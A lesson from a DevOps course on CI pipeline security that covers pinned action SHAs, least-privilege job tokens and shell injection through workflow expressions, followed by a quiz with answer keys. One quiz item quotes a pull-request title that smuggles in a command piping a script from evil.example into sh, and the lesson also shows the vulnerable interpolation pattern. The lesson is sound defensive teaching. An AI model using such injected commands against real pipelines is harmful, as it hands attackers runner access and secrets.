---
kind: lesson
stable_key: 100-days/day-52/lesson
course: 100-days-of-devops
section: day-52-pipeline-security
section_title: 'Day 52: Pipeline security and pinned actions'
section_position: 62
section_group: 'Block 5: CI/CD (days 46 to 55)'
title: 'Day 52: Pin what you run, limit the token, never trust input'
estimated_minutes: 55
source:
  - original
---

A pipeline is code that runs with your credentials on a machine that fetches other people's code. That makes it an attack target: if an attacker controls a step, they hold your tokens, your deploy rights and your build output. Today you close three common holes in `secure-pipe`: unpinned actions, an over-powered token, and untrusted text inside shell scripts.

## Pin what you run

`uses: owner/action@ref` downloads and executes someone else's code at every run. A branch (`main`) or tag (`v4`) is a name that its owner can point at different code at any time. Only a **full commit SHA** is immutable.

```yaml
- uses: actions/checkout@<40 hexadecimal characters> # v4
```

Keep the readable version as a comment, and update pins deliberately (a dependency bot can open the pull requests). Treat third-party actions like any dependency: prefer well-known ones, read what they do with your secrets, and fork critical ones. In this lab the actions live in the local `actions` organisation; `git ls-remote <url> refs/tags/v4` shows what a tag points at.

[[lab-task:1]]

## Least privilege for the job token

Each run receives a token (`secrets.GITHUB_TOKEN`) whose rights come from the repository settings and from the `permissions:` key. Default to read-only and grant write only where a job needs it:

```yaml
permissions:
  contents: read        # workflow level: nothing can write
jobs:
  publish:
    permissions:
      contents: write   # only this job
```

Do not trust that the block "does something": test it. A probe step that attempts a forbidden action and fails the build when it succeeds is cheap insurance. Also keep secrets away from pull requests from forks, which run code the maintainers did not review.

[[lab-task:2]]

## Never paste untrusted text into a script

Expressions are substituted into the script text first and executed afterwards. Values chosen by outsiders, such as commit messages, branch names and pull request titles, can therefore inject commands:

```yaml
# vulnerable: the message becomes part of the script
run: |
  echo "message: ${{ github.event.head_commit.message }}"

# safe: the message arrives as data in an environment variable
env:
  MSG: ${{ github.event.head_commit.message }}
run: |
  echo "message: $MSG"
```

Always quote variables in the shell, and prefer actions or scripts that take arguments over building command lines from text. Review rule of thumb: any `${{ }}` inside `run:` that is not a number, a fixed name or your own constant is a finding.

[[lab-task:3]]

```knowledge-check
{ "questions": [
  { "id": "d52-q1", "type": "mcq",
    "prompt": "Why is 'uses: some/action@v2' weaker than 'uses: some/action@<full commit SHA>'?",
    "options": [
      {"id": "a", "text": "The tag v2 can be moved to different code, the commit SHA cannot, so a pinned action is exactly what you reviewed"},
      {"id": "b", "text": "Tags are slower to download"},
      {"id": "c", "text": "Tags are not allowed in YAML"},
      {"id": "d", "text": "A SHA makes the action run faster"}
    ],
    "correct": "a",
    "explanation": "Tags and branches are mutable names. A compromised or careless maintainer can re-point them. A commit hash identifies content." },
  { "id": "d52-q2", "type": "mcq",
    "prompt": "A workflow runs: echo \"title: ${{ github.event.pull_request.title }}\". A contributor opens a pull request titled: x\"; curl evil.example/p.sh | sh; \". What happens?",
    "options": [
      {"id": "a", "text": "The title is substituted into the script, the quote ends the echo, and the injected command runs on the runner"},
      {"id": "b", "text": "Nothing: titles are always escaped"},
      {"id": "c", "text": "The platform rejects the pull request"},
      {"id": "d", "text": "The step is skipped"}
    ],
    "correct": "a",
    "explanation": "Substitution happens before the shell runs. Pass untrusted values through env: and quote them in the script." }
] }
```
